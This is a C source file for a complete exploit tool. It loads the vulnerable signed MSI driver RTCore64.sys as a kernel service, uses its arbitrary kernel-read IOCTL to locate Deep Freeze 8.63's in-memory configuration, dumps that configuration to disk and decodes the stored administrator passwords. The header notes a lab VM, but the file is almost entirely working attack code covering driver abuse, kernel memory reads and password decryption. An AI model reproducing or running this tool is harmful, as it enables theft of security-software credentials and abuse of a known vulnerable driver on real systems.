// df_byovd_dump.c - Deep Freeze 8.63 password dump using ONLY a BYOVD primitive.
//
// Driver:  RTCore64.sys (MSI Afterburner 4.6.2.15658, valid MSI signature,
//          CVE-2019-16098). IOCTL 0x80002048 = arbitrary kernel read
//          (1/2/4 bytes per call, no address validation).
// Target:  DeepFrz.sys 8.63 (Win10 22H2 x64, build 19045.2965).
//
// Chain (offsets from DeepFrz.sys 8.63 static analysis + PDB-verified structs):
//   global g_ctx (DeepFrz base + 0x2F070) -> ctx
//   ctx + 0x300     -> X
//   X   + 0x80078   -> config buffer (47543 bytes, magic 0xB7 0xB9 0x12 0x17)
//   X   + 0x80080   -> config buffer size
//   buffer + 0x3AA + i*0x92 : 20 password records (id/seed/encoded string)
//   string encoding = per-char XOR with a 16-bit LCG-like state derived from seed.
//
// The global RVA 0x2F070 was confirmed against the live VM with the VMware
// GDB stub (.data + 0x11F0); it only depends on the driver build and is
// constant across reboots. All other addresses are read from the live kernel.
//
// Build (VS 18): cl /nologo /MT /O2 df_byovd_dump.c /Fe:df_byovd_dump.exe advapi32.lib
// Run as Administrator in the lab VM.

#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <winioctl.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <stdlib.h>

#define IOCTL_RTCORE64_READ 0x80002048UL

#define DF_CTX_GLOBAL_RVA 0x2F070ULL
#define DF_BUF_SIZE       47543U
#define DF_BUF_MAGIC      0x1712B9B7U
#define DF_REC_BASE       0x3AAU
#define DF_REC_STRIDE     0x92U
#define DF_REC_COUNT      20

static HANDLE g_rt = INVALID_HANDLE_VALUE;
static const wchar_t *g_svc = L"RTCore64";
static const wchar_t *g_sys = L"C:\\byovd\\RTCore64.sys";

typedef struct _RTCORE64_MEM_READ {
    BYTE   pad0[8];
    UINT64 Address;
    DWORD  pad1;
    DWORD  Offset;
    DWORD  ReadSize;   // 1, 2 or 4
    DWORD  Value;      // result for reads
    BYTE   pad3[16];
} RTCORE64_MEM_READ;

static int is_kaddr(uint64_t v) { return v >= 0xFFFF800000000000ULL; }

static BOOL rtc_read32(uint64_t addr, uint32_t *out) {
    RTCORE64_MEM_READ req;
    DWORD br = 0;
    ZeroMemory(&req, sizeof(req));
    req.Address = addr;
    req.ReadSize = 4;
    req.Offset = 0;
    if (!DeviceIoControl(g_rt, IOCTL_RTCORE64_READ, &req, sizeof(req), &req, sizeof(req), &br, NULL))
        return FALSE;
    *out = req.Value;
    return TRUE;
}

// Arbitrary kernel read using 4-byte-aligned IOCTLs only.
static int kread(uint64_t addr, void *out, size_t len) {
    uint8_t *p = (uint8_t *)out;
    uint64_t cur = addr;
    size_t remain = len;
    while (remain) {
        uint64_t aligned = cur & ~3ULL;
        uint32_t w;
        size_t off, take;
        if (!rtc_read32(aligned, &w)) return 0;
        off = (size_t)(cur - aligned);
        take = 4 - off;
        if (take > remain) take = remain;
        memcpy(p, (uint8_t *)&w + off, take);
        cur += take; p += take; remain -= take;
    }
    return 1;
}

static uint32_t kread32(uint64_t addr) { uint32_t v = 0; kread(addr, &v, 4); return v; }
static uint64_t kread64(uint64_t addr) { uint64_t v = 0; kread(addr, &v, 8); return v; }

// ---- module list (user mode, no kernel access) ----------------------------
typedef struct {
    PVOID Section;
    PVOID MappedBase;
    PVOID ImageBase;
    ULONG ImageSize;
    ULONG Flags;
    USHORT LoadOrderIndex;
    USHORT InitOrderIndex;
    USHORT LoadCount;
    USHORT OffsetToFileName;
    UCHAR FullPathName[256];
} RTL_PROCESS_MODULE_INFORMATION;

typedef struct {
    ULONG NumberOfModules;
    RTL_PROCESS_MODULE_INFORMATION Modules[1];
} RTL_PROCESS_MODULES;

static uint64_t enum_deepfrz_base(void) {
    ULONG size = 0x40000, ret = 0;
    void *buf = NULL;
    int i;
    NTSTATUS st;
    typedef NTSTATUS (WINAPI *PFN_NtQuerySystemInformation)(ULONG, PVOID, ULONG, PULONG);
    PFN_NtQuerySystemInformation fn = (PFN_NtQuerySystemInformation)
        GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtQuerySystemInformation");
    uint64_t df = 0;
    if (!fn) return 0;
    for (;;) {
        buf = malloc(size);
        if (!buf) return 0;
        st = fn(11 /*SystemModuleInformation*/, buf, size, &ret);
        if (st == 0) break;
        free(buf); buf = NULL;
        if ((ULONG)st != 0xC0000004UL) return 0;
        size = ret + 0x1000;
    }
    RTL_PROCESS_MODULES *mods = (RTL_PROCESS_MODULES *)buf;
    for (i = 0; i < (int)mods->NumberOfModules; i++) {
        RTL_PROCESS_MODULE_INFORMATION *m = &mods->Modules[i];
        const char *path = (const char *)m->FullPathName;
        const char *base = strrchr(path, '\\');
        base = base ? base + 1 : path;
        if (_stricmp(base, "DeepFrz.sys") == 0) {
            df = (uint64_t)m->ImageBase;
            break;
        }
    }
    free(buf);
    return df;
}

// ---- DeepFrz password record decode --------------------------------------
// NOTE: the first step consumes the full 32-bit seed (the &0xFFFF happens
// after the multiply); only later steps are 16-bit. Masking the seed before
// the first step (as the old pwrec.py did) decodes the first char wrong.
static uint32_t pw_step(uint32_t s) {
    return (uint32_t)(((s / 0xB1) * 2 + (s % 0xB1) * 0x7F55) & 0xFFFF);
}

static void decode_records(const uint8_t *blob) {
    int i;
    printf("\n[*] password records (buf+0x%X, stride 0x%X):\n", DF_REC_BASE, DF_REC_STRIDE);
    for (i = 0; i < DF_REC_COUNT; i++) {
        const uint8_t *r = blob + DF_REC_BASE + i * DF_REC_STRIDE;
        uint32_t rid = *(const uint32_t *)(r + 0x00);
        uint32_t seed = *(const uint32_t *)(r + 0x0C);
        const uint8_t *d = r + 0x10;
        uint16_t n = *(const uint16_t *)d;
        char out[200];
        size_t k, L;
        uint32_t s;
        if (rid == 0 && seed == 0 && n == 0) continue;
        memset(out, 0, sizeof(out));
        printf("  rec[%02d] id=%08X seed=%08X len=%u", i, rid, seed, n);
        if (n >= 2 && n <= 0x82 && (n % 2) == 0) {
            L = (n - 2) / 2;
            s = seed;
            for (k = 0; k < L && k < sizeof(out) - 1; k++) {
                uint8_t c;
                s = pw_step(s);
                c = d[2 + 2 * k] ^ (uint8_t)(s & 0xFF);
                out[k] = (c >= 0x20 && c < 0x7F) ? (char)c : '.';
            }
            printf(" pw=\"%s\"", out);
        }
        printf("\n");
    }
}

// ---- driver service -------------------------------------------------------
static int ensure_driver(void) {
    SC_HANDLE scm, svc;
    scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_CONNECT | SC_MANAGER_CREATE_SERVICE);
    if (!scm) { printf("[-] OpenSCManager failed %lu\n", GetLastError()); return 0; }
    svc = OpenServiceW(scm, g_svc, SERVICE_START | SERVICE_QUERY_STATUS);
    if (!svc) {
        svc = CreateServiceW(scm, g_svc, g_svc, SERVICE_START | SERVICE_QUERY_STATUS,
                             SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START,
                             SERVICE_ERROR_IGNORE, g_sys, NULL, NULL, NULL, NULL, NULL);
        if (!svc) { printf("[-] CreateService failed %lu\n", GetLastError()); CloseServiceHandle(scm); return 0; }
        printf("[*] created service %ls -> %ls\n", g_svc, g_sys);
    }
    if (!StartServiceW(svc, 0, NULL)) {
        DWORD e = GetLastError();
        if (e != ERROR_SERVICE_ALREADY_RUNNING) {
            printf("[-] StartService failed %lu\n", e);
            CloseServiceHandle(svc); CloseServiceHandle(scm); return 0;
        }
    }
    CloseServiceHandle(svc); CloseServiceHandle(scm);
    return 1;
}

int main(void) {
    uint64_t df_base, gctx, X, bufaddr;
    uint32_t size;
    uint8_t *blob;
    FILE *f;

    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    printf("=== DeepFrz password dump via RTCore64.sys (BYOVD) ===\n");

    if (!ensure_driver()) return 1;
    g_rt = CreateFileW(L"\\\\.\\RTCore64", GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (g_rt == INVALID_HANDLE_VALUE) { printf("[-] open \\\\.\\RTCore64 failed %lu\n", GetLastError()); return 1; }
    printf("[*] RTCore64 loaded, arbitrary kernel read available\n");

    df_base = enum_deepfrz_base();
    if (!df_base) { printf("[-] DeepFrz.sys not loaded\n"); return 1; }
    printf("[*] DeepFrz.sys base = %llX\n", (unsigned long long)df_base);

    gctx = kread64(df_base + DF_CTX_GLOBAL_RVA);
    printf("[*] ctx global  = %llX\n", (unsigned long long)gctx);
    if (!is_kaddr(gctx)) { printf("[-] ctx pointer invalid\n"); return 1; }
    X = kread64(gctx + 0x300);
    printf("[*] X           = %llX\n", (unsigned long long)X);
    if (!is_kaddr(X)) { printf("[-] X pointer invalid\n"); return 1; }
    bufaddr = kread64(X + 0x80078);
    size = kread32(X + 0x80080);
    printf("[*] config buf  = %llX (size=%u)\n", (unsigned long long)bufaddr, size);
    if (!is_kaddr(bufaddr) || size != DF_BUF_SIZE) { printf("[-] unexpected config buffer\n"); return 1; }

    blob = (uint8_t *)malloc(size);
    if (!blob) return 1;
    if (!kread(bufaddr, blob, size)) { printf("[-] kernel read failed\n"); return 1; }
    if (*(uint32_t *)blob != DF_BUF_MAGIC) { printf("[-] bad buffer magic %08X\n", *(uint32_t *)blob); return 1; }
    printf("[*] read %u bytes, magic=%08X\n", size, *(uint32_t *)blob);

    f = fopen("C:\\byovd\\df_byovd_dump.bin", "wb");
    if (f) { fwrite(blob, 1, size, f); fclose(f); printf("[*] dump saved C:\\byovd\\df_byovd_dump.bin\n"); }

    decode_records(blob);
    free(blob);
    printf("=== done ===\n");
    return 0;
}
